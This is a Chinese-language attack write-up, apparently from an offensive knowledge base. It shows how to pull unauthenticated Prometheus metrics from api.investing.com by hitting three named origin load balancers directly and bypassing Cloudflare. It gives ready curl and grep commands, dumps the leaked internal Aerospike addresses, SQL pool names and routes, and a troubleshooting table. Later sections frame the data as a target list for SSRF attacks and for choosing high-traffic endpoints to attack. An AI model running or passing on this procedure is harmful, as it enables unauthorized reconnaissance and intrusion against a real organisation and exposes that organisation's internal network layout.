# api.investing.com /metrics 未授权 Prometheus 指标 → 三套 Aerospike 集群内网地址泄露

## 0. 原理

后端 Go 服务（go1.25.14，内部名 `seoService`）注册了 Prometheus client 指标，`/metrics` 挂在业务 vhost 上
且未加任何鉴权/来源限制。当该 vhost 的源站 LB（GCP 转发规则，回显 `server: istio-envoy`）对公网 443
直连开放时，用「IP 字面量 URL + Host 头」即可绕过前置 CDN 直接取到指标正文。

指标里的 label 是攻击者最想要的东西：

- `service="<内网IP:端口>"` → 后端依赖（本例 Aerospike 三节点，常在同一 label 内逗号分隔）
- `handler="<METHOD /path>"` → 真实业务路由与状态码分布
- `db_name="<池名>"` → 内部 SQL 连接池
- `go_info{version=...}` → 运行时版本，可与 CVE 比对

## 1. 前置条件

| 项 | 值（本次实测） |
|---|---|
| 入口 | `https://{35.201.99.42, 34.98.75.24, 35.244.251.109}/metrics`，`Host: api.investing.com` |
| 中间件回显 | `server: istio-envoy`、`Via: 1.1 google`，无 `cf-ray` / `cf-mitigated` |
| 凭据 | 无。零 Cookie / 零 Token / 零账号 |
| 网络姿势 | `--noproxy "*"`（requests: `trust_env=False`），IP 字面量 URL（不发域名 SNI） |
| 传输 | 443 直连开放；若证书校验失败可 `-k`（本例即用 `-k`） |

## 2. 复现

### 2.1 主请求

```bash
curl.exe -sk -m 20 --noproxy "*" -o api_metrics.txt \
  -w "%{http_code} %{size_download}\n" \
  "https://<LB_IP>/metrics" -H "Host: api.investing.com"
```

实测多次（同一 vhost，计数随时间增长）：

```
# 2026-11-06 19:34 UTC  LB 35.201.99.42
200 20344
# 2026-11-06 19:38 UTC  LB 35.201.99.42
200 21538
# 2026-11-07            LB 34.98.75.24
200 20288
# 2026-11-07            LB 35.244.251.109
200 20447
```

响应头：

```
HTTP/1.1 200 OK
content-type: text/plain; version=0.0.4; charset=utf-8
Content-Length: 21538
server: istio-envoy
Via: 1.1 google
```

响应体关键行（无任何认证头）：

```
go_info{version="go1.25.14"} 1

go_sql_open_connections{db_name="repl"} 2
go_sql_open_connections{db_name="src"} 1

payload_size_bytes_bucket{direction="out",handler="set",host="api.investing.com",
  proto="aerospike",
  service="10.119.10.42:3000,10.119.10.44:3000,10.119.10.43:3000",le="64"} 140315

request_total{direction="in",handler="POST /api/seo/getDataLayerPopulator",
  host="api.investing.com",ok="true",proto="http",status="200"} 228486
```

### 2.2 三套区域部署（本次新增的关键结论）

逐 IP 抓取并比对 `service=` label，可把 LB 与后端集群、区域一一对应：

| LB IP | /metrics 字节 | Aerospike `service=` | getDataLayerPopulator 200 累计 |
|---|---|---|---|
| 35.201.99.42 | 20,344 → 21,538 | `10.119.10.42:3000,10.119.10.44:3000,10.119.10.43:3000` | 182,447 → 228,486 |
| 34.98.75.24 | 20,288 | `10.118.10.12:3000,10.118.10.4:3000,10.118.10.23:3000` | 2.478262e+06 |
| 35.244.251.109 | 20,447 | `10.117.10.60:3000,10.117.10.58:3000,10.117.10.59:3000` | 2.655729e+06 |

三套集群（10.119 / 10.118 / 10.117 段）互不相同 ⇒ 至少三套独立区域部署。
计数差异（2e5 vs 2.4–2.6e6）说明各区域流量量级不同，可作为挑选主攻目标的依据。
只测一台 LB 会显著低估内网拓扑与暴露面。

### 2.3 必做对照：排除 LB 对任意 Host 的默认 200

```bash
curl.exe -sk --noproxy "*" -o /dev/null -w "%{http_code} %{size_download}\n" \
  "https://<LB_IP>/metrics" -H "Host: zzqrandom.api.investing.com"
```

实测：`404 0`

补充对照：

```
Host: endpoints.investing.com        -> 404 24B {"message":"Not Found"}
Host: auth.api.investing.com         -> 404 9B  "Not Found"
Host: members.api.investing.com      -> 404 0B
Host: mobile-settings.investing.com  -> 404 0B
```

同一 IP、同一路径，只换 Host 就 404 → 泄露来自 `api.investing.com` 服务的路由表命中，
不是 LB 的通用兜底回包。这一步不做，结论只能算「LB 可达」。

### 2.4 信道定性（为什么说它免 Cloudflare）

| 观察 | 含义 |
|---|---|
| `server: istio-envoy` + `Via: 1.1 google` | 命中 GCP 转发规则后的 Envoy 侧，不是 CF 边缘 |
| 无 `cf-ray` / `cf-mitigated` | 请求没有经过 Cloudflare |
| URL 用 IP 字面量、Host 头带域名 | 不做域名 SNI 解析，绕开本地代理/DNS 对域名的重定向 |

### 2.5 情报提取

```bash
# 后端集群 / 内网地址
grep -oE 'service="[^"]*"' api_metrics.txt | sort -u

# 业务 handler 清单（真实流量，不是猜的）
grep -oE 'handler="[^"]*"' api_metrics.txt | sort -u

# 内部 SQL 连接池名
grep -oE 'db_name="[^"]*"' api_metrics.txt | sort -u

# 挑高流量接口做优先级
grep -E 'status="200"' api_metrics.txt | sort -t'}' -k2 -nr | head

# 运行时版本
grep -oE 'go_info\{[^}]*\}' api_metrics.txt
```

实测泄露面：

| 类型 | 内容 |
|---|---|
| 内网依赖 | Aerospike 三套集群：`10.119.10.42/43/44:3000`、`10.118.10.12/4/23:3000`、`10.117.10.58/59/60:3000`（三节点全量在单个 label 里） |
| 内部 SQL 池 | `repl`、`src` |
| 运行时 | `go1.25.14` |
| 业务路由 | `POST /api/seo/getDataLayerPopulator`（status=200，累计 1.8e5 ~ 2.6e6）等 |
| 流量结构 | `payload_size_bytes_bucket` 出向 Aerospike 计数，可判断服务主要依赖方向 |

### 2.6 时间线（同条目多次抓取）

| 时间 | LB | 字节数 | getDataLayerPopulator 200 计数 | finding |
|---|---|---|---|---|
| 2026-11-06 19:34 UTC | 35.201.99.42 | 20344 | 182447 | 1187 |
| 2026-11-06 19:38 UTC | 35.201.99.42 | 21538 | 228486 | 1188 |
| 2026-11-07 | 34.98.75.24 | 20288 | 2478262 | 1192 |
| 2026-11-07 | 35.244.251.109 | 20447 | 2655729 | 1192 |

计数同向增长 → 指标是活体采集，不是 CDN/中间层缓存回放；这也顺手排除「缓存误报」。

## 3. 判据

三条同时成立：

1. HTTP 200，`content-type` 含 `version=0.0.4`（Prometheus 文本格式）；
2. 正文含 `go_info` / `*_total` / `service=` 等真实指标行，不是 HTML 或 SPA 回落；
3. 换一个不相关 Host 打同一路径返回 **404**（空体或 JSON，如 `{"message":"Not Found"}`），
   证明 vhost 路由命中，而非 default server。

加分项：响应头 `server: istio-envoy` 且**无** `cf-ray` / `cf-mitigated` → 吃到源站信道；
间隔数分钟二次抓取，字节数/计数增长，证明非缓存。

## 4. 失败原因对照

| 现象 | 原因 / 处置 |
|---|---|
| `server: cloudflare` 或出现 `cf-ray` | 本机代理按 SNI/Host 改写了流量：加 `--noproxy "*"`，URL 改 IP 字面量，去掉 `--resolve domain:443:IP` |
| 404 空体 / 404 JSON | Host 不在该 LB 的 vhost 表，或 IP 不是这条业务链入口；用 DoH 逐子域解 A 找共用 LB IP |
| 200 但正文 HTML | 打到静态站/SPA 回落，不是指标端点 |
| 401 / 403 | 该服务给 /metrics 加了鉴权或 IP 白名单，本手法不成立 |
| 连接超时 | 源站设了 CDN 源段 ACL 或已下线；先用第三方多国 TCP 探活证伪（见 KB 778） |
| 证书报错 | 用 IP 直连时 SNI 与证书不匹配属正常，加 `-k`；不要因此误判端点不存在 |

## 5. 后续用法与边界

- `service=` 里取到的 `10.x:3000` 作为 **SSRF / Host 伪造的精确打击目标清单**与内网拓扑测绘依据；
  未验证从公网可直接连通，不要据此宣称「内网已突破」。
- `handler=` 清单按 status=200 计数排序 → 挑真实高流量接口做定向只读测试，比目录爆破高效得多。
- `go_info` 版本 → 与 Go 标准库 / 依赖 CVE 清单比对，只作为线索，不编造结论。
- 本条只证明「未授权读取服务自身运行指标与内网拓扑」，**未证明可无凭据读取任何用户数据**；
  不要用指标计数差异反推用户身份或数据量。

## 6. 与既有条目的关系

- **KB 784**（`investing-api-pprof-unauth-goroutine-heap-cpu`）：**同一组 LB、同一个
  `api.investing.com` vhost、同一个 Go 进程**，暴露点是 `/debug/pprof/*`（cmdline/栈/heap/CPU）。
  与本条互补：先用 `/metrics` 拿路由清单与后端集群，再用 pprof 拿源码结构、依赖精确版本与区域实例差异。
- **KB 779**（`cloudflare-前置站源站-lb-直连整段绕过...`）：那台 LB 是 `34.149.87.153`，
  且同一 LB 上 `Host: api.investing.com` 打业务路径是 404。本组是三台**另一批** LB
  （`35.201.99.42` / `34.98.75.24` / `35.244.251.109`）上的 `api.investing.com` vhost；
  信道姿势（IP 字面量 + Host 头、无 SNI）可直接复用 KB 779 的校准方法。
- **KB 775**：不同服务（FastAPI conversation-api）、不同入口、不同泄露内容（pod IP / k8s service 名）。
  共用「找匿名 /metrics」思路，资产与证据完全不同。
- **KB 777**：DNS 侧泄露 RFC1918 段；本条是应用层指标泄露内网地址，可互相印证。